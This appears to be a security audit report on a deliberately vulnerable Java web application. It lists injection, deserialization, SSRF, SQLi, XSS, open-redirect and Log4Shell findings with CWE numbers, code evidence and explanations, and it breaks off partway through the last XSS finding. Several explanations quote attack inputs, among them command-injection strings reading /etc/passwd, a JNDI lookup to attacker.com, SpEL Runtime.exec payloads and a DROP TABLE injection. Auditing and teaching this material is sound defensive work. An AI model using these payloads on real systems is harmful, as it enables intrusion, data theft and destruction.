
## src/main/java/org/joychou/RMI/Server.java

### [HIGH] Insecure Java RMI Configuration
- **File**: `src/main/java/org/joychou/RMI/Server.java`:20
- **CWE**: CWE-502
- **Evidence**:
```java
              LocateRegistry.createRegistry(1099);
              Registry registry = LocateRegistry.getRegistry();
              registry.bind("Hello", stub);
```
- **Explanation**: The code creates a Java RMI registry and binds a remote object without any security manager or authentication mechanism. Java RMI uses Java serialization for communication. If the RMI registry or the remote object accepts untrusted input (which is the default behavior in this configuration), an attacker can send malicious serialized objects to the RMI port (1099). This can lead to Remote Code Execution (RCE) if the classpath contains vulnerable deserialization gadgets (e.g., Commons Collections, Spring, etc.). Even if the specific `sayHello` method is simple, the RMI infrastructure itself is exposed to deserialization attacks.

## src/main/java/org/joychou/controller/CommandInject.java

### [CRITICAL] OS Command Injection via Unsanitized User Input
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:27`
- **CWE**: CWE-78
- **Evidence**:
```java
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filepath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInject` method directly concatenates the user-supplied `filepath` parameter into a shell command string executed via `sh -c`. An attacker can inject arbitrary shell commands by providing a payload such as `/tmp; cat /etc/passwd` or using command substitution like `$(whoami)`. This allows remote code execution (RCE) with the privileges of the application process.

### [CRITICAL] OS Command Injection via HTTP Host Header
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:44`
- **CWE**: CWE-78
- **Evidence**:
```java
        String host = request.getHeader("host");
        logger.info(host);
        String[] cmdList = new String[]{"sh", "-c", "curl " + host};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInjectHost` method retrieves the `Host` header from the HTTP request and directly concatenates it into a `curl` command executed via `sh -c`. Since the `Host` header is fully controlled by the client, an attacker can inject arbitrary commands (e.g., `localhost; cat /etc/passwd`) to achieve remote code execution.

### [HIGH] Potential OS Command Injection via Weak Input Filtering
- **File**: `src/main/java/org/joychou/controller/CommandInject.java:57`
- **CWE**: CWE-78
- **Evidence**:
```java
        String filterFilePath = SecurityUtil.cmdFilter(filepath);
        if (null == filterFilePath) {
            return "Bad boy. I got u.";
        }
        String[] cmdList = new String[]{"sh", "-c", "ls -la " + filterFilePath};
        ProcessBuilder builder = new ProcessBuilder(cmdList);
        builder.redirectErrorStream(true);
        Process process = builder.start();
```
- **Explanation**: The `codeInjectSec` method relies on `SecurityUtil.cmdFilter` to sanitize input before passing it to `sh -c`. Unless `cmdFilter` implements a strict allowlist (e.g., only alphanumeric characters and specific safe symbols), blacklisting common shell metacharacters is often bypassable (e.g., using backticks, `$IFS`, or other encoding tricks). If the filter is incomplete, this endpoint remains vulnerable to command injection.

## src/main/java/org/joychou/controller/Cors.java

### [HIGH] CORS Misconfiguration allowing arbitrary origin reflection with credentials
- **File**: `src/main/java/org/joychou/controller/Cors.java:28`
- **CWE**: CWE-942
- **Evidence**:
```java
        String origin = request.getHeader("origin");
        response.setHeader("Access-Control-Allow-Origin", origin); // set origin from header
        response.setHeader("Access-Control-Allow-Credentials", "true");  // allow cookie
```
- **Explanation**: The application reflects the `Origin` header directly into the `Access-Control-Allow-Origin` response header and explicitly enables `Access-Control-Allow-Credentials`. This allows any malicious website to make cross-origin requests to this endpoint with the victim's cookies (session tokens, etc.) and read the response. An attacker can host a malicious page that triggers a request to this endpoint; the browser will send the victim's cookies, and the server will respond with `Access-Control-Allow-Origin: <attacker-domain>`, allowing the attacker's JavaScript to read the sensitive data returned in `info`.

### [MEDIUM] CORS Misconfiguration allowing wildcard origin
- **File**: `src/main/java/org/joychou/controller/Cors.java:36`
- **CWE**: CWE-942
- **Evidence**:
```java
        response.setHeader("Access-Control-Allow-Origin", "*");
```
- **Explanation**: The endpoint sets `Access-Control-Allow-Origin` to `*`. While this does not allow credentials to be sent (browsers block cookies with wildcard CORS), it allows any website to read the response data. If the `info` string or similar endpoints return sensitive information that is not intended to be public, this constitutes an information disclosure vulnerability. Even if the data is currently static, this pattern is dangerous if the endpoint logic changes to return user-specific data.

### [MEDIUM] CORS Misconfiguration via wildcard path mapping
- **File**: `src/main/java/org/joychou/controller/Cors.java:41`
- **CWE**: CWE-942
- **Evidence**:
```java
    @GetMapping("*")
    @RequestMapping("/vuln/crossOrigin")
    public String vuls3() {
        return info;
    }
```
- **Explanation**: The `@GetMapping("*")` annotation combined with `@RequestMapping("/vuln/crossOrigin")` creates a very broad mapping. While the primary risk here is usually related to how Spring Security or other filters handle CORS for these paths, the wildcard mapping itself can lead to unintended exposure of endpoints if CORS configurations are applied globally or via filters that match these paths. More critically, if a global CORS filter is configured to allow all origins for paths matching `*`, this endpoint becomes accessible to any origin. Without explicit secure CORS configuration for this specific handler, it relies on the default or global configuration which might be insecure. However, the most direct vulnerability is the lack of explicit secure CORS handling for this endpoint, potentially exposing it if global settings are permissive.

## src/main/java/org/joychou/controller/Deserialize.java

### [CRITICAL] Insecure Deserialization via Java Native Serialization
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:49`
- **CWE**: CWE-502
- **Evidence**:
```java
        ByteArrayInputStream bytes = new ByteArrayInputStream(decoded);
        ObjectInputStream in = new ObjectInputStream(bytes);
        in.readObject();
        in.close();
```
- **Explanation**: The application deserializes data from a user-controlled cookie (`rememberMe`) using Java's native `ObjectInputStream` without any validation or filtering. An attacker can craft a malicious serialized object (e.g., using tools like `ysoserial` with Commons Collections gadgets) and send it in the cookie. When `readObject()` is called, the malicious code executes, leading to Remote Code Execution (RCE).

### [CRITICAL] Insecure Deserialization via Jackson `enableDefaultTyping`
- **File**: `src/main/java/org/joychou/controller/Deserialize.java:91`
- **CWE**: CWE-502
- **Evidence**:
```java
        ObjectMapper mapper = new ObjectMapper();
        mapper.enableDefaultTyping();
        try {
            Object obj = mapper.readValue(payload, Object.class);
```
- **Explanation**: The `ObjectMapper` is configured with `enableDefaultTyping()`, which allows Jackson to deserialize arbitrary classes specified in the JSON payload. This is a known vulnerability vector for deserialization attacks. An attacker can provide a JSON payload containing a malicious class name (e.g., JNDI injection gadgets like `org.jsecurity.realm.jndi.JndiRealmFactory` as hinted in the comments) to trigger remote code execution or other malicious actions.

## src/main/java/org/joychou/controller/Fastjson.java

### [CRITICAL] Insecure Deserialization via Fastjson AutoType
- **File**: `src/main/java/org/joychou/controller/Fastjson.java:23`
- **CWE**: CWE-502
- **Evidence**:
```java
              JSONObject ob = JSON.parseObject(params);
```
- **Explanation**: The application uses `com.alibaba.fastjson.JSON.parseObject` to deserialize user-supplied input (`params`) from an HTTP POST request. Fastjson is vulnerable to deserialization attacks if `AutoType` is enabled (which is the default in older versions or if explicitly enabled). An attacker can send a crafted JSON payload containing the `@type` field to instantiate arbitrary classes. As demonstrated in the `main` method of the same file (line 32-33), this can lead to Remote Code Execution (RCE) by loading malicious bytecode (e.g., via `com.sun.org.apache.xalan.internal.xsltc.trax.TemplatesImpl`). Even if the specific `main` method is not exposed, the `Deserialize` endpoint at `/fastjson/deserialize` is directly vulnerable to this attack vector.

## src/main/java/org/joychou/controller/FileUpload.java

### [CRITICAL] Path Traversal in File Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:62`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + file.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: The `singleFileUpload` method directly concatenates the user-supplied `file.getOriginalFilename()` with the upload directory path without sanitization. An attacker can provide a filename containing path traversal sequences (e.g., `../../etc/cron.d/malicious` or `../webapps/ROOT/shell.jsp`) to write files to arbitrary locations on the server's filesystem. This can lead to Remote Code Execution (RCE) if the attacker writes to a web-accessible directory or a system startup script, or Denial of Service (DoS) by overwriting critical system files.

### [CRITICAL] Path Traversal in Picture Upload
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:144`
- **CWE**: CWE-22
- **Evidence**:
```java
Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
Files.write(path, bytes);
```
- **Explanation**: Similar to the previous vulnerability, the `uploadPicture` method uses `multifile.getOriginalFilename()` directly in the file path construction. Although there are checks for file extension and MIME type, these checks do not prevent path traversal characters (like `../`) from being included in the filename. An attacker can upload a file with a valid image extension (e.g., `../../shell.jsp.jpg`) or manipulate the filename to escape the intended upload directory, potentially leading to arbitrary file write and RCE.

### [HIGH] Race Condition / TOCTOU in File Validation
- **File**: `src/main/java/org/joychou/controller/FileUpload.java:93`
- **CWE**: CWE-367
- **Evidence**:
```java
File excelFile = convert(multifile);
// ... validation logic ...
if (!isImageFlag) {
    logger.error("[-] File is not Image");
    deleteFile(filePath);
    return "Upload failed. Illeagl picture.";
}
// ...
try {
    // Get the file and save it somewhere
    byte[] bytes = multifile.getBytes();
    Path path = Paths.get(UPLOADED_FOLDER + multifile.getOriginalFilename());
    Files.write(path, bytes);
}
```
- **Explanation**: The code performs a "Time-of-Check to Time-of-Use" (TOCTOU) race condition. It first converts the uploaded file to a temporary file (`convert` method) to validate if it is an image (`isImage`). If validation passes, it then writes the *original* `multifile` bytes to the final destination. An attacker could potentially exploit this by sending a request that passes the image check but then modifying the file content in transit or exploiting the gap between validation and the final write, although the primary risk here is that the validation is performed on a copy while the final write uses the original stream, which might be manipulated if the underlying `MultipartFile` implementation is not thread-safe or if the attacker can influence the stream state. More critically, the `convert` method writes to a predictable path (`randomFilePath` is static and updated), which can lead to race conditions if multiple uploads occur simultaneously, potentially causing one user's file to be validated against another's or causing file corruption/deletion issues.

## src/main/java/org/joychou/controller/Jwt.java

### [HIGH] JWT Signature Verification Bypass / Algorithm Confusion
- **File**: `src/main/java/org/joychou/controller/Jwt.java:60`
- **CWE**: CWE-347 (Improper Verification of Cryptographic Signature)
- **Evidence**:
```java
        String nickname = JwtUtils.getNicknameByJavaJwt(user_cookie);
```
- **Explanation**: The code retrieves a JWT from a cookie and passes it directly to `JwtUtils.getNicknameByJavaJwt` for parsing. In many Java JWT libraries (such as older versions of `java-jwt` or `jjwt`), if the library is not explicitly configured to enforce a specific algorithm (e.g., `HMAC256`), it may default to accepting the `alg` header from the token itself. An attacker can craft a JWT with the `alg` set to `none` (unsigned) or a different algorithm, and if the `getNicknameByJavaJwt` method does not strictly validate the signature against a known secret/key, the application will accept the forged token. This allows an attacker to impersonate any user by modifying the `nickname` claim in the JWT payload without needing the signing key.

## src/main/java/org/joychou/controller/Log4j.java

### [CRITICAL] Log4Shell (JNDI Injection)
- **File**: `src/main/java/org/joychou/controller/Log4j.java:20`
- **CWE**: CWE-502
- **Evidence**:
```java
    @RequestMapping(value = "/log4j")
    public String log4j(String token) {
        logger.error(token);
        return token;
    }
```
- **Explanation**: The application passes user-controlled input (`token`) directly to the Log4j logger. If the application uses a vulnerable version of Apache Log4j2 (specifically versions 2.0-beta9 through 2.14.1), the logger will interpret JNDI lookup strings (e.g., `${jndi:ldap://attacker.com/exploit}`) within the message. This allows an attacker to trigger a JNDI lookup, potentially leading to Remote Code Execution (RCE) by loading malicious classes from a remote LDAP or RMI server.

## src/main/java/org/joychou/controller/PathTraversal.java

### [CRITICAL] Path Traversal
- **File**: `src/main/java/org/joychou/controller/PathTraversal.java:25`
- **CWE**: CWE-22
- **Evidence**:
```java
    @GetMapping("/path_traversal/vul")
    public String getImage(String filepath) throws IOException {
        return getImgBase64(filepath);
    }
```
- **Explanation**: The endpoint `/path_traversal/vul` accepts a user-controlled `filepath` parameter and passes it directly to `getImgBase64`, which uses it to construct a `File` object and read its contents. There is no validation or sanitization of the input. An attacker can use directory traversal sequences (e.g., `../../../../../etc/passwd`) to read arbitrary files from the server's filesystem, leading to sensitive information disclosure.

## src/main/java/org/joychou/controller/QLExpress.java

### [CRITICAL] Remote Code Execution via Unsafe Expression Evaluation
- **File**: `src/main/java/org/joychou/controller/QLExpress.java:26`
- **CWE**: CWE-94 (Improper Control of Generation of Code ('Code Injection'))
- **Evidence**:
```java
        String express = WebUtils.getRequestBody(req);
        System.out.println(express);
        ExpressRunner runner = new ExpressRunner();
        DefaultContext<String, Object> context = new DefaultContext<String, Object>();
        Object r = runner.execute(express, context, null, true, false);
```
- **Explanation**: The `/vuln1` endpoint directly evaluates user-supplied input from the HTTP request body as a QLExpress script without any sanitization or security restrictions. QLExpress allows invoking Java methods and classes. An attacker can craft a malicious expression to instantiate dangerous classes (e.g., `java.net.URLClassLoader`, `java.lang.Runtime`) to load remote code or execute arbitrary system commands, leading to full Remote Code Execution (RCE). The comment in lines 16-18 explicitly demonstrates this attack vector.

## src/main/java/org/joychou/controller/Rce.java

### [CRITICAL] OS Command Injection via Runtime.exec
- **File**: `src/main/java/org/joychou/controller/Rce.java:36`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/runtime/exec")
    public String CommandExec(String cmd) {
        Runtime run = Runtime.getRuntime();
        StringBuilder sb = new StringBuilder();

        try {
            Process p = run.exec(cmd);
```
- **Explanation**: The `CommandExec` method takes a user-supplied `cmd` parameter directly from the HTTP request and passes it to `Runtime.getRuntime().exec()`. Since no validation or sanitization is performed, an attacker can inject arbitrary operating system commands. This allows for full remote code execution (RCE) on the server, leading to complete system compromise.

### [CRITICAL] OS Command Injection via ProcessBuilder
- **File**: `src/main/java/org/joychou/controller/Rce.java:68`
- **CWE**: CWE-78
- **Evidence**:
```java
    @GetMapping("/ProcessBuilder")
    public String processBuilder(String cmd) {

        StringBuilder sb = new StringBuilder();

        try {
            String[] arrCmd = {"/bin/sh", "-c", cmd};
            ProcessBuilder processBuilder = new ProcessBuilder(arrCmd);
            Process p = processBuilder.start();
```
- **Explanation**: The `processBuilder` method accepts a `cmd` parameter and constructs a shell command using `/bin/sh -c`. This explicitly invokes the shell to interpret the user input, allowing for complex command injection (e.g., chaining commands with `;`, `|`, or `&&`). An attacker can execute arbitrary system commands, resulting in RCE.

### [CRITICAL] Remote Code Execution via Script Engine (Nashorn)
- **File**: `src/main/java/org/joychou/controller/Rce.java:100`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("/jscmd")
    public void jsEngine(String jsurl) throws Exception{
        // js nashorn javascript ecmascript
        ScriptEngine engine = new ScriptEngineManager().getEngineByName("js");
        Bindings bindings = engine.getBindings(ScriptContext.ENGINE_SCOPE);
        String cmd = String.format("load(\"%s\")", jsurl);
        engine.eval(cmd, bindings);
    }
```
- **Explanation**: The `jsEngine` method uses the Nashorn JavaScript engine to evaluate code. It constructs a `load()` command using a user-supplied `jsurl`. An attacker can host a malicious JavaScript file on a remote server that uses Java interop (e.g., `java.lang.Runtime.getRuntime().exec(...)`) to execute arbitrary commands. Even if the URL is not directly controlled, the `load` function itself can be abused if the engine allows loading local files or if the URL points to attacker-controlled content. This leads to RCE.

### [CRITICAL] Insecure Deserialization via SnakeYAML
- **File**: `src/main/java/org/joychou/controller/Rce.java:113`
- **CWE**: CWE-502
- **Evidence**:
```java
    @GetMapping("/vuln/yarm")
    public void yarm(String content) {
        Yaml y = new Yaml();
        y.load(content);
    }
```
- **Explanation**: The `yarm` method uses the default `Yaml` constructor to parse user-supplied `content`. SnakeYAML's default constructor allows the instantiation of arbitrary Java objects via YAML tags (e.g., `!!javax.script.ScriptEngineManager`). Attackers can craft malicious YAML payloads that trigger gadget chains (such as loading remote JARs via `URLClassLoader`) to achieve Remote Code Execution. This is a well-known vulnerability in SnakeYAML when not using `SafeConstructor`.

### [CRITICAL] Remote Code Execution via Groovy Shell
- **File**: `src/main/java/org/joychou/controller/Rce.java:129`
- **CWE**: CWE-94
- **Evidence**:
```java
    @GetMapping("groovy")
    public void groovyshell(String content) {
        GroovyShell groovyShell = new GroovyShell();
        groovyShell.evaluate(content);
    }
```
- **Explanation**: The `groovyshell` method passes user-supplied `content` directly to `GroovyShell.evaluate()`. Groovy is a powerful scripting language that has full access to the Java runtime environment. An attacker can provide Groovy code such as `"open -a Calculator".execute()` or more malicious payloads to execute arbitrary system commands, leading to RCE.

## src/main/java/org/joychou/controller/SQLI.java

### [CRITICAL] SQL Injection via String Concatenation in JDBC
- **File**: `src/main/java/org/joychou/controller/SQLI.java:65`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
logger.info(sql);
ResultSet rs = statement.executeQuery(sql);
```
- **Explanation**: The `username` parameter from the HTTP request is directly concatenated into the SQL query string without sanitization or parameterization. An attacker can inject arbitrary SQL commands (e.g., `' OR '1'='1` or `'; DROP TABLE users; --`) to bypass authentication, extract sensitive data from the database, or modify/delete data.

### [CRITICAL] SQL Injection via Incorrect PreparedStatement Usage
- **File**: `src/main/java/org/joychou/controller/SQLI.java:149`
- **CWE**: CWE-89
- **Evidence**:
```java
String sql = "select * from users where username = '" + username + "'";
PreparedStatement st = con.prepareStatement(sql);
```
- **Explanation**: Although `PreparedStatement` is used, the SQL query string is constructed via string concatenation before being passed to `prepareStatement`. This defeats the purpose of prepared statements, as the injection occurs during the query construction phase. An attacker can inject SQL payloads into the `username` parameter, leading to full database compromise.

### [CRITICAL] SQL Injection in MyBatis Mapper (Vulnerable Method 1)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:183`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln01(username);
```
- **Explanation**: The controller passes the `username` parameter directly to `userMapper.findByUserNameVuln01`. Based on the method name and the provided Javadoc example (`select * from users where username = 'joychou' or '1'='1'`), the underlying MyBatis mapper likely uses `${}` interpolation instead of `#{}` parameter binding. This allows attackers to inject SQL commands via the `username` parameter.

### [CRITICAL] SQL Injection in MyBatis Mapper (Vulnerable Method 2)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:193`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln02(username);
```
- **Explanation**: Similar to the previous vulnerability, the `username` parameter is passed to `userMapper.findByUserNameVuln02`. The Javadoc indicates a `LIKE` query constructed with string interpolation (`'%joychou' or '1'='1%'`), suggesting the use of unsafe `${}` syntax in the MyBatis XML or annotation, leading to SQL injection.

### [CRITICAL] SQL Injection in MyBatis Mapper (Order By Clause)
- **File**: `src/main/java/org/joychou/controller/SQLI.java:203`
- **CWE**: CWE-89
- **Evidence**:
```java
return userMapper.findByUserNameVuln03(sort);
```
- **Explanation**: The `sort` parameter is passed directly to `userMapper.findByUserNameVuln03`. The Javadoc example (`select * from users order by id desc-- asc`) demonstrates that the `sort` value is injected directly into the `ORDER BY` clause. Since `ORDER BY` clauses often cannot be parameterized using standard `#{}` bindings in MyBatis, developers frequently use `${}` interpolation, which is vulnerable to SQL injection. An attacker can manipulate the sort order or inject subqueries.

## src/main/java/org/joychou/controller/SSRF.java

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `URLConnectionVuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:45`
- **CWE**: CWE-918
- **Evidence**:
```java
    @RequestMapping(value = "/urlConnection/vuln", method = {RequestMethod.POST, RequestMethod.GET})
    public String URLConnectionVuln(String url) {
        return HttpUtils.URLConnection(url);
    }
```
- **Explanation**: The endpoint accepts a user-controlled `url` parameter and passes it directly to `HttpUtils.URLConnection` without any validation or sanitization. As noted in the code comments, this method supports protocols like `file`, `ftp`, `mailto`, etc. An attacker can exploit this to read local files (e.g., `file:///etc/passwd`), access internal services, or perform port scanning.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `httpURLConnectionVuln`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:88`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpURLConnection/vuln")
    public String httpURLConnectionVuln(@RequestParam String url) {
        return HttpUtils.HttpURLConnection(url);
    }
```
- **Explanation**: Similar to the previous vulnerability, this endpoint passes the user-supplied `url` directly to `HttpUtils.HttpURLConnection` without validation. This allows attackers to make arbitrary requests from the server, potentially accessing internal network resources or sensitive metadata services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `openStream`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:119`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/openStream")
    public void openStream(@RequestParam String url, HttpServletResponse response) throws IOException {
        // ...
        URL u = new URL(url);
        // ...
        inputStream = u.openStream(); // send request
        // ...
    }
```
- **Explanation**: The `openStream` endpoint constructs a `java.net.URL` object from the user-controlled `url` parameter and calls `openStream()`. This method supports various protocols including `file`, `jar`, and `netdoc`. An attacker can use this to read arbitrary files from the server's filesystem (e.g., `file:///etc/passwd`) or access internal services.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `HttpSyncClients`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:266`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/HttpSyncClients/vuln")
    public String HttpSyncClients(@RequestParam("url") String url) {
        return HttpUtils.HttpAsyncClients(url);
    }
```
- **Explanation**: This endpoint passes the user-controlled `url` directly to `HttpUtils.HttpAsyncClients` without any security checks. This allows an attacker to force the server to make arbitrary HTTP requests to internal or external resources, leading to SSRF.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `RestTemplateUrlBanRedirects`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:278`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln1")
    public String RestTemplateUrlBanRedirects(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttpBanRedirects(url, headers);
    }
```
- **Explanation**: The `url` parameter is passed directly to `httpService.RequestHttpBanRedirects`. Although the name suggests redirects are banned, the initial request is still made to the user-controlled URL. If the underlying `RestTemplate` implementation does not strictly validate the protocol or host before connecting, this is vulnerable to SSRF.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `RestTemplateUrl`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:286`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/restTemplate/vuln2")
    public String RestTemplateUrl(String url){
        HttpHeaders headers = new HttpHeaders();
        headers.setContentType(MediaType.APPLICATION_JSON_UTF8);
        return httpService.RequestHttp(url, headers);
    }
```
- **Explanation**: This endpoint passes the user-controlled `url` to `httpService.RequestHttp`. Without visible validation in the controller, this is a direct SSRF vector, allowing attackers to interact with internal services or external malicious endpoints.

### [CRITICAL] Server-Side Request Forgery (SSRF) via Unvalidated URL in `hutoolHttp`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:299`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/hutool/vuln")
    public String hutoolHttp(String url){
        return HttpUtil.get(url);
    }
```
- **Explanation**: The `url` parameter is passed directly to `HttpUtil.get` (from Hutool library). Hutool's `HttpUtil` does not perform SSRF protection by default. An attacker can supply internal IPs or malicious URLs to trigger SSRF.

### [HIGH] DNS Rebinding SSRF in `DnsRebind`
- **File**: `src/main/java/org/joychou/controller/SSRF.java:309`
- **CWE**: CWE-918
- **Evidence**:
```java
    @GetMapping("/dnsrebind/vuln")
    public String DnsRebind(String url) {
        java.security.Security.setProperty("networkaddress.cache.negative.ttl" , "0");
        if (!SecurityUtil.checkSSRFWithoutRedirect(url)) {
            return "Dangerous url";
        }
        return HttpUtil.get(url);
    }
```
- **Explanation**: The code attempts to mitigate SSRF by checking the URL with `SecurityUtil.checkSSRFWithoutRedirect`. However, it explicitly sets `networkaddress.cache.negative.ttl` to `0`, which disables DNS caching for negative responses. More critically, if `checkSSRFWithoutRedirect` resolves the hostname to an IP to check it, but `HttpUtil.get` performs its own resolution later, an attacker can use DNS rebinding. The attacker sets a short TTL for a domain that initially resolves to a safe IP (passing the check) but then resolves to an internal IP (e.g., `127.0.0.1`) when `HttpUtil.get` makes the actual request. The explicit cache manipulation and reliance on a separate check vs. fetch pattern make this vulnerable to DNS rebinding attacks.

## src/main/java/org/joychou/controller/SSTI.java

### [CRITICAL] Server-Side Template Injection (SSTI) in Apache Velocity
- **File**: `src/main/java/org/joychou/controller/SSTI.java:37`
- **CWE**: CWE-1336
- **Evidence**:
```java
        Velocity.evaluate(context, swOut, "test", template);
```
- **Explanation**: The application directly passes the user-controlled `template` parameter from the HTTP request to `Velocity.evaluate()`. Apache Velocity templates allow the execution of arbitrary Java code via reflection (e.g., accessing `java.lang.Runtime`). An attacker can craft a malicious template string to execute arbitrary commands on the server, leading to Remote Code Execution (RCE). The code comment even provides a proof-of-concept payload for opening a calculator, confirming the vulnerability.

## src/main/java/org/joychou/controller/SpEL.java

### [CRITICAL] SpEL Injection leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:27`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
    @RequestMapping("/spel/vuln1")
    public String spel_vuln1(String value) {
        ExpressionParser parser = new SpelExpressionParser();
        return parser.parseExpression(value).getValue().toString();
    }
```
- **Explanation**: The application directly passes user-controlled input (`value`) to the Spring Expression Language (SpEL) parser and evaluates it using the default `StandardEvaluationContext` (implicitly used when no context is provided). This allows an attacker to inject arbitrary SpEL expressions. By using type references like `T(java.lang.Runtime).getRuntime().exec('command')`, an attacker can execute arbitrary operating system commands on the server, leading to full Remote Code Execution (RCE).

### [CRITICAL] SpEL Injection leading to Remote Code Execution (RCE)
- **File**: `src/main/java/org/joychou/controller/SpEL.java:40`
- **CWE**: CWE-917 (Improper Neutralization of Special Elements used in an Expression Language Statement)
- **Evidence**:
```java
    @RequestMapping("spel/vuln2")
    public String spel_vuln2(String value) {
        StandardEvaluationContext context = new StandardEvaluationContext();
        SpelExpressionParser parser = new SpelExpressionParser();
        Expression expression = parser.parseExpression(value, new TemplateParserContext());
        Object x = expression.getValue(context);    // trigger vulnerability point
        return x.toString();   // response
    }
```
- **Explanation**: Similar to `vuln1`, this endpoint evaluates user-controlled input as a SpEL expression. Although it uses `TemplateParserContext` (which requires expressions to be wrapped in `#{...}`), it explicitly creates a `StandardEvaluationContext`. This context grants full access to Java types and methods. An attacker can send a payload like `#{T(java.lang.Runtime).getRuntime().exec('id')}` to execute arbitrary commands, resulting in Remote Code Execution.

## src/main/java/org/joychou/controller/URLRedirect.java

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:33`
- **CWE**: CWE-601
- **Evidence**:
```java
    @GetMapping("/redirect")
    public String redirect(@RequestParam("url") String url) {
        return "redirect:" + url;
    }
```
- **Explanation**: The `redirect` method takes a user-supplied `url` parameter and directly concatenates it with the Spring MVC `redirect:` prefix. This allows an attacker to craft a URL that redirects the user to an arbitrary external domain (e.g., `http://localhost:8080/urlRedirect/redirect?url=http://evil.com`). This can be used for phishing attacks, bypassing referrer checks, or stealing session tokens if the target site is vulnerable to other issues.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:45`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/setHeader")
    @ResponseBody
    public static void setHeader(HttpServletRequest request, HttpServletResponse response) {
        String url = request.getParameter("url");
        response.setStatus(HttpServletResponse.SC_MOVED_PERMANENTLY); // 301 redirect
        response.setHeader("Location", url);
    }
```
- **Explanation**: The `setHeader` method retrieves the `url` parameter from the request and sets it directly as the `Location` header in a 301 response. There is no validation or whitelisting of the destination URL. An attacker can exploit this to redirect victims to malicious sites, facilitating phishing or malware distribution.

### [HIGH] Open Redirect
- **File**: `src/main/java/org/joychou/controller/URLRedirect.java:56`
- **CWE**: CWE-601
- **Evidence**:
```java
    @RequestMapping("/sendRedirect")
    @ResponseBody
    public static void sendRedirect(HttpServletRequest request, HttpServletResponse response) throws IOException {
        String url = request.getParameter("url");
        response.sendRedirect(url); // 302 redirect
    }
```
- **Explanation**: The `sendRedirect` method uses `response.sendRedirect(url)` with a user-controlled `url` parameter without any validation. This is a classic open redirect vulnerability, allowing attackers to redirect users to arbitrary external URLs, which can be used in phishing campaigns or to bypass security controls that rely on domain trust.

## src/main/java/org/joychou/controller/XSS.java

### [HIGH] Reflected Cross-Site Scripting (XSS)
- **File**: `src/main/java/org/joychou/controller/XSS.java:29`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/reflect")
    @ResponseBody
    public static String reflect(String xss) {
        return xss;
    }
```
- **Explanation**: The `reflect` method directly returns the user-supplied `xss` parameter without any sanitization or encoding. Since the method is annotated with `@ResponseBody`, Spring will serialize the return value directly into the HTTP response body. If the client's browser interprets the response as HTML (which is common for text/html content types or if the browser sniffs the content), an attacker can inject arbitrary JavaScript code via the `xss` query parameter. This allows for session hijacking, defacement, or phishing attacks.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie
- **File**: `src/main/java/org/joychou/controller/XSS.java:43`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/store")
    @ResponseBody
    public String store(String xss, HttpServletResponse response) {
        Cookie cookie = new Cookie("xss", xss);
        response.addCookie(cookie);
        return "Set param into cookie";
    }
```
- **Explanation**: The `store` method takes the `xss` parameter and stores it directly into a cookie named "xss" without validation or encoding. While setting a cookie itself doesn't execute code, this is the first step of a Stored XSS attack. The vulnerability is realized when the data is retrieved and rendered.

### [HIGH] Stored Cross-Site Scripting (XSS) via Cookie Retrieval
- **File**: `src/main/java/org/joychou/controller/XSS.java:57`
- **CWE**: CWE-79
- **Evidence**:
```java
    @RequestMapping("/stored/show")
    @ResponseBody
    public String show(@CookieValue("xss") String xss) {
        return xss;
    }
```
